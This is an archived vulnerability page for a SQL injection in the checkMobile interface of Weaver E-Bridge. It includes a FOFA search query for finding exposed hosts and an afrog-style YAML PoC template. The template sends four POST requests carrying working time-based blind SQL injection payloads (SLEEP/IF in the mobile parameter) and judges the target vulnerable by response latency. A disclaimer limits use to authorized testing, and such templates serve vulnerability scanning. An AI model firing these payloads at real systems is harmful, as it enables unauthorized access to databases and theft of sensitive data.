---
title: 'weaver-ebridge-checkmobile-sqli: Weaver E-Bridge CheckMobile SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: Weaver E Bridge
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/weaver-ebridge-checkmobile-sqli.yaml
biupoc_url: https://poc.biu.life/ti/_bHF2WHnNesN89ViI4hrZe7Ha-gZJTkMcl1t7fov4ugDu6dI8vJwcQGVkK38hX1X_7EfbVn1C8TOuSoBrY-FdAxIo_QNCttq-4qNYphuw0eMbpqqsUJO
references:
- https://blog.csdn.net/qq_45675619/article/details/122992094
- https://blog.csdn.net/m0_61368098/article/details/126477320
- https://www.ddpoc.com/DVB-2025-9223.html
- https://blog.csdn.net/baidu_25299117/article/details/140979726
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
- https://www.wlaqsys.com/archives/12979
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
---

# weaver-ebridge-checkmobile-sqli: Weaver E-Bridge CheckMobile SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_bHF2WHnNesN89ViI4hrZe7Ha-gZJTkMcl1t7fov4ugDu6dI8vJwcQGVkK38hX1X_7EfbVn1C8TOuSoBrY-FdAxIo_QNCttq-4qNYphuw0eMbpqqsUJO) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Weaver E Bridge
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Weaver E-Bridge system has a SQL injection vulnerability in the checkMobile interface.The vulnerability allows attackers to execute arbitrary SQL commands and obtain sensitive database information.FOFA: app="泛微-云桥e-Bridge"

## PoC

```yaml
id: weaver-ebridge-checkmobile-sqli
info:
  name: Weaver E-Bridge CheckMobile SQL Injection
  author: ZacharyZcR
  severity: critical
  verified: true
  description: |
    Weaver E-Bridge system has a SQL injection vulnerability in the checkMobile interface.
    The vulnerability allows attackers to execute arbitrary SQL commands and obtain sensitive database information.
    FOFA: app="泛微-云桥e-Bridge"
  reference:
    - https://github.com/wy876/POC/blob/main/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AE%E4%BA%91%E6%A1%A5e-Bridge%E7%B3%BB%E7%BB%9FcheckMobile%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  tags: ecology,ebridge,sqli
  created: 2024/12/30

rules:
  r0:
    request:
      method: POST
      path: /taste/checkMobile?company=1&mobile=1%27%20AND%20(SELECT%208094%20FROM%20(SELECT(SLEEP(10-(IF(18015%3E3469,0,4)))))mKjk)%20OR%20%27KQZm%27=%27REcX&openid=1&source=1&userName=1
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'"mainlogo":') &&
      response.latency <= 12000 &&  
      response.latency >= 10000
  r1:
    request:
      method: POST
      path: /taste/checkMobile?company=1&mobile=1%27%20AND%20(SELECT%208094%20FROM%20(SELECT(SLEEP(6-(IF(18015%3E3469,0,4)))))mKjk)%20OR%20%27KQZm%27=%27REcX&openid=1&source=1&userName=1
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'"mainlogo":') &&
      response.latency <= 8000 &&  
      response.latency >= 6000
  r2:
    request:
      method: POST
      path: /taste/checkMobile?company=1&mobile=1%27%20AND%20(SELECT%208094%20FROM%20(SELECT(SLEEP(10-(IF(18015%3E3469,0,4)))))mKjk)%20OR%20%27KQZm%27=%27REcX&openid=1&source=1&userName=1
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'"mainlogo":') &&
      response.latency <= 12000 &&  
      response.latency >= 10000
  r3:
    request:
      method: POST
      path: /taste/checkMobile?company=1&mobile=1%27%20AND%20(SELECT%208094%20FROM%20(SELECT(SLEEP(6-(IF(18015%3E3469,0,4)))))mKjk)%20OR%20%27KQZm%27=%27REcX&openid=1&source=1&userName=1
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'"mainlogo":') &&
      response.latency <= 8000 &&  
      response.latency >= 6000
expression: r0() && r1() && r2() && r3()
```

独立文件：[`pocs/2025/2025_weaver-ebridge-checkmobile-sqli-weaver-e-bridge-checkmobile-sql-injection.yaml`](../../pocs/2025/2025_weaver-ebridge-checkmobile-sqli-weaver-e-bridge-checkmobile-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/weaver-ebridge-checkmobile-sqli.yaml
- https://blog.csdn.net/qq_45675619/article/details/122992094
- https://blog.csdn.net/m0_61368098/article/details/126477320
- https://www.ddpoc.com/DVB-2025-9223.html
- https://blog.csdn.net/baidu_25299117/article/details/140979726
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
- https://www.wlaqsys.com/archives/12979
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
